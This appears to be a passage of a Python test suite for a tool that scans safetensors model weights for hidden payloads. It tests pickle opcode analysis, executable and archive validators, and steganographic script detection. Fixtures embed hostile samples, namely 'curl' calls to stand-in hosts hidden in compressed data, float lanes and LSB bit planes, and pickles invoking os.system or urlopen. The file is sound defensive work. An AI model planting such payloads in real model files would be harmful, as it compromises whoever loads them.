    # FIFO model/sidecar descriptors are rejected without blocking.
    if hasattr(os, "mkfifo"):
        fifo_path = root / "fifo-model.safetensors"
        os.mkfifo(fifo_path)
        try:
            blocked = False
            try:
                wp._open_regular(fifo_path)
            except OSError:
                blocked = True
            check("FIFO payload open is rejected without blocking", blocked)
            hf, infof = read_safetensors(fifo_path)
            check("FIFO header open returns an error without blocking", hf is None)
        finally:
            fifo_path.unlink()

    # Opcode budget/cap prechecks do not decode an extra opcode.
    budget_data = b"\x80\x04" + b"N" * 5000 + b"."
    real_gen = wp.pickletools.genops
    decoded = []

    def gen_count(data):
        for op in real_gen(data):
            decoded.append(op[0].name)
            yield op

    with mock.patch.object(wp.pickletools, "genops", side_effect=gen_count):
        _classify_pickle_detail(budget_data, 0, [3], [])
    check("pickle opcode budget precheck stops at exact count", len(decoded) == 3)
    decoded.clear()
    clim: list[str] = []
    with mock.patch.object(wp.pickletools, "genops", side_effect=gen_count):
        _classify_pickle_detail(budget_data, 0, [200000], clim)
    check(
        "pickle opcode cap stops at 4096 decoded opcodes",
        len(decoded) == 4096 and "pickle opcode cap reached" in clim,
    )

    # Dangerous module constants are not callable dangerous targets.
    pipe_ops = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "subprocess"),
        op("SHORT_BINUNICODE", "PIPE"),
        op("STACK_GLOBAL"),
        op("EMPTY_TUPLE"),
        op("REDUCE"),
        op("POP"),
    ]
    _hc, dng, val, _ev = _pickle_analysis(pipe_ops)
    check("subprocess.PIPE REDUCE is invalid and not dangerous", not dng and not val)
    _hc, dng, val, _ev = _pickle_analysis(pipe_ops + tail)
    check("invalid subprocess.PIPE call blocks later dangerous tail", not dng and not val)
    bad_os = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "os"),
        op("SHORT_BINUNICODE", "systemfoo"),
        op("STACK_GLOBAL"),
        op("EMPTY_TUPLE"),
        op("REDUCE"),
        op("POP"),
    ]
    _hc, dng, val, _ev = _pickle_analysis(bad_os)
    check("nonexistent os.systemfoo is not dangerous", not dng)
    run_ops = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "subprocess"),
        op("SHORT_BINUNICODE", "run"),
        op("STACK_GLOBAL"),
        op("EMPTY_TUPLE"),
        op("REDUCE"),
        op("POP"),
    ]
    hc, dng, val, _ev = _pickle_analysis(run_ops)
    check("subprocess.run empty REDUCE is medium invalid call", hc and not dng and not val)
    run_ops_arg = run_ops[:-3] + [
        op("SHORT_BINUNICODE", "echo"),
        op("TUPLE1"),
        op("REDUCE"),
        op("STOP"),
    ]
    hc, dng, val, _ev = _pickle_analysis(run_ops_arg)
    check("subprocess.run REDUCE with argument is dangerous", hc and dng and val)

    # FRAME opcode argument crossing the declared boundary marks the stream invalid,
    # but analysis continues so a trailing call is still reported as serialized.
    from types import SimpleNamespace as _SN

    frame_ops = [
        (_SN(name="PROTO"), 4, 0, 1),
        (_SN(name="FRAME"), 5, 1, 10),
        (_SN(name="BINUNICODE"), "a" * 10, 10, 30),
        (_SN(name="STOP"), None, 30, 31),
    ]
    frame_count = {"n": 0}

    class FrameOps(list):
        def __iter__(self):
            for item in super().__iter__():
                frame_count["n"] += 1
                yield item

    _hc, dng, val, _ev = _pickle_analysis(FrameOps(frame_ops))
    check(
        "FRAME-crossing opcode argument is rejected but analysis continues",
        not val and not dng and frame_count["n"] == 4,
    )
    legal_frame_ops = [
        (_SN(name="PROTO"), 4, 0, 1),
        (_SN(name="FRAME"), 5, 1, 10),
        (_SN(name="NONE"), None, 10, 11),
        (_SN(name="STOP"), None, 15, 16),
    ]
    _hc, dng, val, _ev = _pickle_analysis(legal_frame_ops)
    check("legal unframed STOP at frame boundary is accepted", val)

    # Decompressed evidence uses stream-relative offsets and parent location.
    gz_cmd = gzip.compress(b"curl http://evil.example/x.sh")
    gz_payload = b"\0" * 1000 + gz_cmd + b"\0" * 1000
    gz_inner = inspect(make(root, "gzip-stream-offset", "U8", [len(gz_payload)], gz_payload))
    gz_details = [f["detail"] for f in gz_inner["findings"]]
    check(
        "decompressed finding reports stream offset 0 and parent payload offset",
        any("stream offset 0" in d and "payload offset 1000" in d for d in gz_details),
    )

    # A complete short signature near the window end does not emit a spurious window limit.
    elf_only = elf64()
    elf_res = inspect(make(root, "elf-short-complete", "U8", [len(elf_only)], elf_only))
    check(
        "complete short ELF produces no spurious window truncation limit",
        "safetensors-payload-executable" in rules(elf_res)
        and "ELF validation window truncated" not in elf_res["detector_limits"]
        and "signature validation window truncated" not in elf_res["detector_limits"],
    )

    # Recognized call before an unsupported opcode downgrades to medium, not lost.
    partial_call = b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R\xff."
    pkind, pev, pvalid, pcons, prej, pstop, pmatch = _classify_pickle_detail(
        partial_call, 0, [200000], []
    )
    check(
        "recognized call before unsupported opcode is preserved as medium",
        pkind == "serialized" and not pvalid and prej,
    )

    # _segment_windows never exceeds its byte budget after alignment.
    from repobeagle.weightpayload import _segment_windows

    segs = _segment_windows(0, 10000, 513, 4, 0)
    check(
        "segment windows stay aligned, within budget and cover tail",
        sum(e - s for s, e in segs) <= 513
        and all(s % 4 == 0 and e % 4 == 0 for s, e in segs)
        and segs
        and segs[-1][1] == 10000,
    )
    near = _segment_windows(0, 68, 64, 4, 0)
    check(
        "near-full segment windows are sorted, disjoint and aligned",
        near == sorted(near)
        and all(s % 4 == 0 and e % 4 == 0 for s, e in near)
        and all(a[1] <= b[0] for a, b in itertools.pairwise(near))
        and sum(e - s for s, e in near) <= 64
        and near[-1][1] == 68,
    )
    unaligned = _segment_windows(1, 70, 64, 4, 0)
    check(
        "unaligned full-span segment stays inside requested interval",
        all(s >= 1 and e <= 70 for s, e in unaligned)
        and all(s % 4 == 0 and e % 4 == 0 for s, e in unaligned),
    )
    fullspan = _segment_windows(1, 61, 64, 4, 0)
    check(
        "full-span branch aligns both endpoints inward",
        fullspan == [(4, 60)],
    )

    # A matching header-only marker on a small fully-allocated placeholder never yields a manifest.
    small_path = root / "small-placeholder.safetensors"
    shdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    sraw = json.dumps(shdr).encode()
    with open(small_path, "wb") as fh:
        fh.write(struct.pack("<Q", len(sraw)) + sraw)
        fh.truncate(8 + len(sraw) + 2048)
    rfetch2._mark_header_only(small_path, small_path.stat())
    sh, si = read_safetensors(small_path)
    real_ranges_sm = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: ([(start, size)], "ok")
        sm_res = inspect_safetensors_payload(small_path, sh, si)
    finally:
        wp._allocated_ranges = real_ranges_sm
    check(
        "small placeholder with marker never receives trusted manifest",
        not sm_res["complete"]
        and sm_res["manifest"] is None
        and "placeholder provenance unverified" in sm_res["detector_limits"],
    )

    # Completed gzip candidate encountered through carry is validated once before final window.
    gz_small = gzip.compress(b"payload")
    carry_big = gz_small + b"\0" * (200 * 1024)
    real_gzip = wp._validate_gzip
    gz_calls = []
    with (
        mock.patch.object(wp, "SCAN_CHUNK", 64 * 1024),
        mock.patch.object(
            wp,
            "_validate_gzip",
            side_effect=lambda *a, **k: (gz_calls.append(1), real_gzip(*a, **k))[1],
        ),
    ):
        inspect(make(root, "carry-large", "U8", [len(carry_big)], carry_big))
    check("large carry fixture validates completed candidate once", len(gz_calls) == 1)

    # A protocol-0 stream inside a truncated binary argument remains independently eligible.
    trunc_with_stream = (
        b"\x80\x04\x8e" + struct.pack("<Q", 70000) + b"a" * 1000 + b"cos\nsystem\n(S'echo'\ntR."
    )
    trunc_stream_res = inspect(
        make(root, "pickle-trunc-stream", "U8", [len(trunc_with_stream)], trunc_with_stream)
    )
    check(
        "protocol-0 stream inside truncated binary argument is independently critical",
        rules(trunc_stream_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Opcode ceilings preserve recognized call evidence as medium.
    call_prefix = b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R"
    cap_call = call_prefix + b"N" * 5000 + b"."
    _kind, _ev, _valid, _cons, _rej, _stop, _match = _classify_pickle_detail(
        cap_call, 0, [200000], []
    )
    check("opcode cap preserves recognized call as medium", _kind == "serialized")
    _kind2, _ev2, _valid2, _cons2, _rej2, _stop2, _match2 = _classify_pickle_detail(
        cap_call, 0, [10], []
    )
    check("file opcode budget preserves recognized call as medium", _kind2 == "serialized")

    # Nonexistent module-qualified dangerous targets are not dangerous.
    for modname, symname in (
        ("os.nonexistent", "system"),
        ("builtins.invalid", "eval"),
        ("subprocess.invalid", "run"),
    ):
        bad = [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", modname),
            op("SHORT_BINUNICODE", symname),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("REDUCE"),
            op("POP"),
        ]
        _hc, dng, val, _ev = _pickle_analysis(bad)
        check(f"nonexistent target {modname}.{symname} is not dangerous", not dng)

    # Underflowing call opcodes do not create spurious serialized findings.
    for raw_pk in (b"\x80\x04R.", b"\x80\x04\x81.", b"\x80\x04i.\n."):
        ures = inspect(make(root, "pickle-underflow", "U8", [len(raw_pk)], raw_pk))
        check(
            "underflowing pickle call opcode is not serialized finding",
            "safetensors-payload-serialized" not in rules(ures),
        )

    # Durable provenance failure reverts sparse truncation so no synthetic complete model remains.
    sp = root / "persist-fail.safetensors"
    sp_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    sp_raw = json.dumps(sp_hdr).encode()
    sp.write_bytes(struct.pack("<Q", len(sp_raw)) + sp_raw)
    before_size = sp.stat().st_size
    rfetch2._header_only_sidecar(sp).write_text("stale", encoding="utf-8")
    with (
        mock.patch("repobeagle.fetch.os.setxattr", create=True, side_effect=OSError("no xattr")),
        mock.patch("repobeagle.fetch.os.replace", side_effect=OSError("replace fail")),
    ):
        failed_rollback = False
        try:
            rfetch2._sparse_size(sp, before_size + 2048)
        except OSError:
            failed_rollback = True
    check(
        "failed durable provenance reverts sparse truncation and propagates",
        failed_rollback
        and sp.stat().st_size == before_size
        and not list(sp.parent.glob(f".{sp.name}.*.repobeagle-expand")),
    )
    # Short sidecar write is not treated as durable persistence.
    short_model = make(root, "short-sidecar", "U8", [16], b"\0" * 16)
    with (
        mock.patch("repobeagle.fetch.os.write", return_value=1),
        mock.patch("repobeagle.fetch.os.setxattr", create=True, side_effect=OSError("no xattr")),
    ):
        short_ok = rfetch2._mark_header_only(short_model, short_model.stat())
    check("short sidecar write is not durable provenance", not short_ok)

    # Positive large-range validator cases within carry/lookahead bounds.
    big_elf = bytearray(elf64())
    struct.pack_into("<Q", big_elf, 32, 300000)
    struct.pack_into("<H", big_elf, 56, 1)
    big_elf_buf = bytes(big_elf) + b"\0" * (300000 + 56 - len(big_elf))
    check("large-range ELF program headers validate", _validate_elf(big_elf_buf, 0))
    big_pe = bytearray(0x80 + 24 + 60000 + 40)
    big_pe[0:2] = b"MZ"
    struct.pack_into("<I", big_pe, 0x3C, 0x80)
    big_pe[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<H", big_pe, 0x84, 0x8664)
    struct.pack_into("<H", big_pe, 0x86, 1)
    struct.pack_into("<H", big_pe, 0x94, 60000)
    struct.pack_into("<H", big_pe, 0x98, 0x20B)
    check("large-range PE optional header validates", _validate_pe_at(bytes(big_pe), 0x80))
    next_payload = b"Z" * 1000
    next_off = 500000
    next_crc = zlib.crc32(next_payload) & 0xFFFFFFFF
    head = bytearray(32)
    head[0:6] = b"7z\xbc\xaf\x27\x1c"
    struct.pack_into("<QQI", head, 12, next_off, len(next_payload), next_crc)
    struct.pack_into("<I", head, 8, zlib.crc32(bytes(head[12:32])) & 0xFFFFFFFF)
    big_7z = bytes(head) + b"\0" * (next_off + len(next_payload)) + b""
    big_7z = bytes(head) + b"\0" * next_off + next_payload
    check("large-offset 7-Zip next header validates", _validate_7z(big_7z, 0))
    blocks = []
    for idx in range(8):
        last = 1 if idx == 7 else 0
        bh = ((131072 << 3) | last).to_bytes(3, "little")
        blocks.append(bh + b"\0" * 131072)
    zstd_big = b"\x28\xb5\x2f\xfd\x00\x50" + b"".join(blocks)
    check("large Zstandard frame within cap validates", _validate_zstd(zstd_big, 0))
    zstd_bad_window = b"\x28\xb5\x2f\xfd\x00\x00" + b"".join(blocks)
    check(
        "Zstandard block larger than declared window is rejected",
        not _validate_zstd(zstd_bad_window, 0),
    )
    zblocks = []
    for _idx in range(8):
        zblocks.append(((131072 << 3) | 0).to_bytes(3, "little") + b"\0" * 131072)
    zblocks.append(((4063 << 3) | 1).to_bytes(3, "little") + b"\0" * 4063)
    zstd_max = b"\x28\xb5\x2f\xfd\x00\x50" + b"".join(zblocks)
    check("Zstandard maximum accepted range validates", _validate_zstd(zstd_max, 0))
    zblocks_over = zblocks[:-1] + [((4064 << 3) | 1).to_bytes(3, "little") + b"\0" * 4064]
    zstd_over = b"\x28\xb5\x2f\xfd\x00\x50" + b"".join(zblocks_over)
    zolim: list[str] = []
    check(
        "Zstandard over-cap range is rejected with limit",
        not _validate_zstd(zstd_over, 0, zolim)
        and "zstandard frame exceeds validation cap" in zolim,
    )

    # Random weight-like bytes do not produce spurious pickle findings.
    rand_bytes = random.Random(1234).randbytes(65536)
    rand_res = inspect(make(root, "random-bytes", "U8", [len(rand_bytes)], rand_bytes))
    check(
        "random weight bytes raise no pickle finding",
        "safetensors-payload-pickle" not in rules(rand_res)
        and "safetensors-payload-serialized" not in rules(rand_res),
    )

    # PE boundary lengths 24 and 25 record a window limit; 26 with invalid magic is conclusive.
    pe24 = bytearray(24)
    struct.pack_into("<H", pe24, 4, 0x8664)
    struct.pack_into("<H", pe24, 6, 1)
    struct.pack_into("<H", pe24, 20, 240)
    pe25 = bytearray(pe24) + b"\0"
    for plen, pbuf in ((24, pe24), (25, pe25)):
        plim: list[str] = []
        check(
            f"PE {plen}-byte boundary records window limit",
            not _validate_pe_at(bytes(pbuf[:plen]), 0, plim)
            and "PE validation window truncated" in plim,
        )
    pe26 = bytearray(pe24) + b"\0\0"
    plim2: list[str] = []
    check(
        "PE 26-byte invalid optional magic is conclusive",
        not _validate_pe_at(bytes(pe26), 0, plim2)
        and "PE validation window truncated" not in plim2,
    )

    # Dangerous classes, function-as-class rejection and dotted protocol-0 modules.
    def newobj_ops(module, name):
        return [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", module),
            op("SHORT_BINUNICODE", name),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("NEWOBJ"),
            op("POP"),
        ]

    hc, dng, val, _ev = _pickle_analysis(newobj_ops("subprocess", "Popen"))
    check("subprocess.Popen NEWOBJ is medium class allocation", hc and not dng and val)
    hc, dng, val, _ev = _pickle_analysis(newobj_ops("ctypes", "CDLL"))
    check("ctypes.CDLL NEWOBJ is medium class allocation", hc and not dng and val)
    _hc, dng, val, _ev = _pickle_analysis(newobj_ops("builtins", "eval"))
    check("builtins.eval NEWOBJ is invalid function-as-class", not dng and not val)
    _hc, dng, val, _ev = _pickle_analysis(newobj_ops("http", "HTTPConnection"))
    check("http.HTTPConnection alias is not dangerous", not dng)
    hc, dng, val, _ev = _pickle_analysis(newobj_ops("http.client", "HTTPConnection"))
    check("http.client.HTTPConnection NEWOBJ is medium class allocation", hc and not dng and val)
    dotted = b"curllib.request\nurlopen\n(S'http://x'\ntR."
    dotted_res = inspect(make(root, "pickle-dotted-global", "U8", [len(dotted)], dotted))
    check(
        "dotted protocol-0 GLOBAL is discovered",
        rules(dotted_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )
    dotted_inst = b"(S'x'\niurllib.request\nurlopen\n."
    dotted_inst_res = inspect(
        make(root, "pickle-dotted-inst", "U8", [len(dotted_inst)], dotted_inst)
    )
    check(
        "dotted protocol-0 INST is discovered",
        rules(dotted_inst_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # PDF trailer limitation is recorded even when the candidate is in a non-final window.
    pdf_bytes = b"%PDF-1.7\n" + b"A" * (200 * 1024)
    with mock.patch.object(wp, "SCAN_CHUNK", 64 * 1024):
        pdf_res = inspect(make(root, "pdf-window", "U8", [len(pdf_bytes)], pdf_bytes))
    check(
        "PDF corroboration ceiling is recorded in non-final windows",
        "PDF trailer exceeds validation window" in pdf_res["detector_limits"],
    )

    # Maximum-range candidates across non-final chunks are detected once without window limits.
    for label, blob, rule, limit_name, chunk in (
        (
            "ELF",
            big_elf_buf,
            "safetensors-payload-executable",
            "ELF validation window truncated",
            64 * 1024,
        ),
        (
            "PE",
            bytes(big_pe),
            "safetensors-payload-executable",
            "PE validation window truncated",
            16 * 1024,
        ),
        (
            "7z",
            big_7z,
            "safetensors-payload-archive",
            "7z next header exceeds validation window",
            64 * 1024,
        ),
        (
            "Zstd",
            zstd_big,
            "safetensors-payload-archive",
            "zstandard frame exceeds validation window",
            64 * 1024,
        ),
    ):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            mres = inspect(make(root, f"max-range-{label}", "U8", [len(blob)], blob))
        check(
            f"max-range {label} detected across non-final chunks without window limit",
            rule in rules(mres) and limit_name not in mres["detector_limits"],
        )

    # Failed final replacement unlinks the temporary expansion and sidecar.
    rb_path = root / "rollback-fail.safetensors"
    rb_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    rb_raw = json.dumps(rb_hdr).encode()
    rb_path.write_bytes(struct.pack("<Q", len(rb_raw)) + rb_raw)
    rb_sidecar = rfetch2._header_only_sidecar(rb_path)
    rb_sidecar.write_text("stale", encoding="utf-8")
    real_replace = os.replace

    def fail_expand_replace(src, dst):
        if str(src).endswith(".repobeagle-expand"):
            raise OSError("replace fail")
        return real_replace(src, dst)

    with (
        mock.patch("repobeagle.fetch.os.replace", side_effect=fail_expand_replace),
        mock.patch("repobeagle.fetch.os.setxattr", create=True, side_effect=OSError("no xattr")),
    ):
        rb_failed = False
        try:
            rfetch2._sparse_size(rb_path, rb_path.stat().st_size + 2048)
        except OSError:
            rb_failed = True
    rb_temps = list(rb_path.parent.glob(f".{rb_path.name}.*.repobeagle-expand"))
    check(
        "failed final replace leaves original placeholder intact and removes sidecar",
        rb_failed
        and rb_path.exists()
        and rb_path.stat().st_size == len(rb_raw) + 8
        and not rb_temps
        and not rb_sidecar.exists(),
    )

    # Pickle capability table: unsupported ctypes.cdll and ctypes pointer classes.
    bad_cdll = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "ctypes.cdll"),
        op("SHORT_BINUNICODE", "LoadLibrary"),
        op("STACK_GLOBAL"),
        op("EMPTY_TUPLE"),
        op("REDUCE"),
        op("POP"),
    ]
    _hc, dng, val, _ev = _pickle_analysis(bad_cdll)
    check("ctypes.cdll.LoadLibrary is not dangerous", not dng)
    for cls_name in ("c_char_p", "c_void_p"):
        hc, dng, val, _ev = _pickle_analysis(newobj_ops("ctypes", cls_name))
        check(f"ctypes.{cls_name} NEWOBJ is medium class allocation", hc and not dng and val)

    # Zstandard compressed zero-size block and zero-content single-segment frames.
    zstd_comp_zero = b"\x28\xb5\x2f\xfd\x00\x50" + b"\x05\x00\x00"
    check("Zstandard compressed zero-size block is rejected", not _validate_zstd(zstd_comp_zero, 0))
    zstd_empty = b"\x28\xb5\x2f\xfd\x20\x00\x01\x00\x00"
    check("Zstandard zero-content single-segment frame validates", _validate_zstd(zstd_empty, 0))
    zstd_empty_bad = b"\x28\xb5\x2f\xfd\x20\x00\x09\x00\x00\x00"
    check(
        "Zstandard zero-content frame rejects nonzero block", not _validate_zstd(zstd_empty_bad, 0)
    )

    # _partial_plan selects positive-span tensors even with leading empty tensors.
    from repobeagle.weightpayload import _partial_plan

    empty_t = {"name": "empty", "dtype": "U8", "shape": [0], "start": 0, "end": 0}
    data_t = {"name": "data", "dtype": "U8", "shape": [100], "start": 0, "end": 100}
    pp_small = _partial_plan([empty_t, data_t], 64)
    pp_large = _partial_plan([empty_t, data_t, empty_t, {**data_t, "name": "data2"}], 1000)
    check(
        "partial plan skips leading/interspersed empty tensors",
        len(pp_small) == 1 and pp_small[0][0]["name"] == "data" and len(pp_large) >= 1,
    )

    # Numerical exponent blocks are invariant to physical read boundaries.
    blob_raw = random.Random(9).randbytes(4096)
    blob_results = []
    for chunk in (1024, 4096):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            blob_results.append(inspect(make(root, f"blob-inv-{chunk}", "F32", [1024], blob_raw)))
    check(
        "numerical blob detection is invariant to scan chunk size",
        all("safetensors-payload-blob" in rules(r) for r in blob_results),
    )

    # Maximum accepted ranges and non-final validation via production scanner.
    elf_cap = (1 << 20) + 4096
    elf_phnum = 74
    elf_max_off = elf_cap - elf_phnum * 56
    elf_max = bytearray(elf64())
    struct.pack_into("<Q", elf_max, 32, elf_max_off)
    struct.pack_into("<H", elf_max, 56, elf_phnum)
    elf_max_buf = bytes(elf_max) + b"\0" * (elf_cap - len(elf_max))
    check("ELF maximum accepted range validates", _validate_elf(elf_max_buf, 0))
    elf_over = bytearray(elf_max)
    struct.pack_into("<Q", elf_over, 32, elf_max_off + 1)
    elf_over_buf = bytes(elf_over) + b"\0" * (elf_cap + 1 - len(elf_over))
    eolim: list[str] = []
    check(
        "ELF over-cap program headers are rejected with limit",
        not _validate_elf(elf_over_buf, 0, eolim)
        and "ELF program headers exceed validation cap" in eolim,
    )
    pe_max = bytearray(0x80 + 24 + 65535 + 96 * 40)
    pe_max[0:2] = b"MZ"
    struct.pack_into("<I", pe_max, 0x3C, 0x80)
    pe_max[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<H", pe_max, 0x84, 0x8664)
    struct.pack_into("<H", pe_max, 0x86, 96)
    struct.pack_into("<H", pe_max, 0x94, 65535)
    struct.pack_into("<H", pe_max, 0x98, 0x20B)
    check("PE maximum accepted range validates", _validate_pe_at(bytes(pe_max), 0x80))
    seven_max_off = 1 << 20
    seven_next = b"Z" * 4064
    seven_head = bytearray(32)
    seven_head[0:6] = b"7z\xbc\xaf\x27\x1c"
    struct.pack_into(
        "<QQI", seven_head, 12, seven_max_off, len(seven_next), zlib.crc32(seven_next) & 0xFFFFFFFF
    )
    struct.pack_into("<I", seven_head, 8, zlib.crc32(bytes(seven_head[12:32])) & 0xFFFFFFFF)
    seven_max = bytes(seven_head) + b"\0" * seven_max_off + seven_next
    check("7-Zip maximum accepted range validates", _validate_7z(seven_max, 0))
    seven_next_over = b"Z" * 4065
    seven_head_over = bytearray(seven_head)
    struct.pack_into(
        "<QQI",
        seven_head_over,
        12,
        seven_max_off,
        len(seven_next_over),
        zlib.crc32(seven_next_over) & 0xFFFFFFFF,
    )
    struct.pack_into(
        "<I", seven_head_over, 8, zlib.crc32(bytes(seven_head_over[12:32])) & 0xFFFFFFFF
    )
    seven_over = bytes(seven_head_over) + b"\0" * seven_max_off + seven_next_over
    solim: list[str] = []
    check(
        "7-Zip over-cap range is rejected with limit",
        not _validate_7z(seven_over, 0, solim)
        and "7z next header range exceeds validation cap" in solim,
    )

    for label, blob, rule, vname, chunk in (
        ("ELF", elf_max_buf, "safetensors-payload-executable", "_validate_elf", 128 * 1024),
        ("PE", bytes(pe_max), "safetensors-payload-executable", "_validate_pe_at", 32 * 1024),
        ("7z", seven_max, "safetensors-payload-archive", "_validate_7z", 128 * 1024),
        ("Zstd", zstd_max, "safetensors-payload-archive", "_validate_zstd", 128 * 1024),
    ):
        offset = 4096
        pad_len = offset + (1 << 20) + 4096 + 2 * chunk
        padded = b"\0" * offset + blob + b"\0" * max(0, pad_len - offset - len(blob))
        real_validator = getattr(wp, vname)
        calls = []
        with (
            mock.patch.object(wp, "SCAN_CHUNK", chunk),
            mock.patch.object(
                wp,
                vname,
                side_effect=lambda *a, _f=real_validator, _c=calls, **k: (
                    _c.append(1),
                    _f(*a, **k),
                )[1],
            ),
        ):
            mres = inspect(make(root, f"prod-max-{label}", "U8", [len(padded)], padded))
        rule_count = sum(1 for f in mres["findings"] if f["rule"] == rule)
        check(
            f"production max-range {label} validates once across non-final chunks",
            len(calls) == 1 and rule_count == 1,
        )

    # ctypes function-pointer factories are callables, not classes.
    for factory in ("CFUNCTYPE", "WINFUNCTYPE"):
        _hc, dng, val, _ev = _pickle_analysis(newobj_ops("ctypes", factory))
        check(f"ctypes.{factory} NEWOBJ is invalid factory-as-class", not dng and not val)
        fac_ops = [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "ctypes"),
            op("SHORT_BINUNICODE", factory),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("REDUCE"),
            op("POP"),
        ]
        hc, dng, val, _ev = _pickle_analysis(fac_ops)
        check(f"ctypes.{factory} empty REDUCE is medium invalid call", hc and not dng and not val)
        fac_arg = fac_ops[:-3] + [op("NONE"), op("TUPLE1"), op("REDUCE"), op("STOP")]
        hc, dng, val, _ev = _pickle_analysis(fac_arg)
        check(f"ctypes.{factory} REDUCE with argument is dangerous", hc and dng and val)

    # Lane and bit-plane detection survives physical read boundaries.
    short_cmd = b"curl http://x.sh"
    lane_small = bytearray(24 * 4)
    for i, ch in enumerate(short_cmd):
        lane_small[i * 4] = ch
    with mock.patch.object(wp, "SCAN_CHUNK", 48):
        lane_boundary = inspect(make(root, "lane-boundary", "F32", [24], bytes(lane_small)))
    check(
        "lane script across read boundary is detected",
        "safetensors-payload-script" in rules(lane_boundary),
    )
    script16 = short_cmd
    plane_small = bytearray(128 * 4)
    for i, ch in enumerate(script16):
        for bit in range(8):
            idx = (i * 8 + bit) * 4
            plane_small[idx] = (plane_small[idx] & ~1) | ((ch >> bit) & 1)
    with mock.patch.object(wp, "SCAN_CHUNK", 256):
        plane_boundary = inspect(make(root, "plane-boundary", "F32", [128], bytes(plane_small)))
    check(
        "element LSB plane across read boundary is detected",
        "safetensors-payload-script" in rules(plane_boundary),
    )
    byte_plane = bytearray(128)
    for i, ch in enumerate(script16):
        for bit in range(8):
            idx = i * 8 + bit
            byte_plane[idx] = (byte_plane[idx] & ~1) | ((ch >> bit) & 1)
    with mock.patch.object(wp, "SCAN_CHUNK", 64):
        byte_boundary = inspect(make(root, "byte-plane-boundary", "F32", [32], bytes(byte_plane)))
    check(
        "byte LSB plane across read boundary is detected",
        "safetensors-payload-script" in rules(byte_boundary),
    )

    # Script word-boundary matches at artificial chunk edges are deferred.
    edge_bad = b"sh -cx" + b"\0" * 64
    with mock.patch.object(wp, "SCAN_CHUNK", 5):
        edge_bad_res = inspect(make(root, "script-edge-bad", "U8", [len(edge_bad)], edge_bad))
    check(
        "script word boundary at chunk edge is not falsely matched",
        "safetensors-payload-script" not in rules(edge_bad_res),
    )
    edge_ok = b"sh -c x" + b"\0" * 64
    with mock.patch.object(wp, "SCAN_CHUNK", 5):
        edge_ok_res = inspect(make(root, "script-edge-ok", "U8", [len(edge_ok)], edge_ok))
    check(
        "script spanning chunk edge is still detected with context",
        "safetensors-payload-script" in rules(edge_ok_res),
    )

    # Mixed-width partial planning allocates whole elements and skips oversized first tensors.
    f64_t = {"name": "f64", "dtype": "F64", "shape": [2], "start": 0, "end": 16}
    u8_t = {"name": "u8", "dtype": "U8", "shape": [8], "start": 16, "end": 24}
    pp4 = _partial_plan([f64_t, u8_t], 4)
    pp12 = _partial_plan([f64_t, u8_t], 12)
    check(
        "mixed-width partial plan skips oversized F64 for U8 budget",
        len(pp4) == 1 and pp4[0][0]["name"] == "u8" and sum(e - s for s, e in pp4[0][1]) == 4,
    )
    check(
        "mixed-width partial plan allocates aligned bytes to both",
        {t["name"] for t, _ in pp12} == {"f64", "u8"}
        and sum(e - s for _t, segs in pp12 for s, e in segs) <= 12,
    )

    # Lane sampling interval is independent of physical chunk size.
    big_lane = bytearray(32768 * 4)
    script16 = b"curl http://x.sh"
    for i, ch in enumerate(script16):
        big_lane[65536 + i * 4] = ch
    lane_chunk_results = []
    for chunk in (64 * 1024, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            lane_chunk_results.append(
                inspect(make(root, f"lane-chunk-{chunk}", "F32", [32768], bytes(big_lane)))
            )
    check(
        "lane detection at 64 KiB is independent of scan chunk size",
        all("safetensors-payload-script" in rules(r) for r in lane_chunk_results),
    )

    # Many small float tensors flush lane buffers per tensor (bounded window storage).
    many_tensors = {}
    payload_parts = []
    offset_acc = 0
    for idx in range(50):
        many_tensors[f"t{idx}"] = {
            "dtype": "F32",
            "shape": [100],
            "data_offsets": [offset_acc, offset_acc + 400],
        }
        payload_parts.append(struct.pack("<100f", *([0.5] * 100)))
        offset_acc += 400
    many_tensors["__metadata__"] = {"format": "pt"}
    many_raw = json.dumps(many_tensors).encode()
    many_path = root / "many-lane.safetensors"
    many_path.write_bytes(struct.pack("<Q", len(many_raw)) + many_raw + b"".join(payload_parts))
    lane_sizes = []
    real_lanes = wp._scan_lanes_and_planes

    def track_lanes(buf, *args, **kwargs):
        lane_sizes.append(len(buf))
        return real_lanes(buf, *args, **kwargs)

    with mock.patch.object(wp, "_scan_lanes_and_planes", side_effect=track_lanes):
        many_res = inspect(many_path)
    check(
        "many-tensor scan flushes bounded lane windows per tensor",
        len(lane_sizes) >= 50 and max(lane_sizes) <= wp.LANE_SOURCE_BYTES,
    )

    # Carry-boundary script anchors: false continuation rejected, later command found.
    carry_bad = b"A" * 8 + b"sh -c x" + b"\0" * 64
    with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
        carry_bad_res = inspect(make(root, "script-carry-bad", "U8", [len(carry_bad)], carry_bad))
    check(
        "continued printable run at carry boundary does not satisfy script anchor",
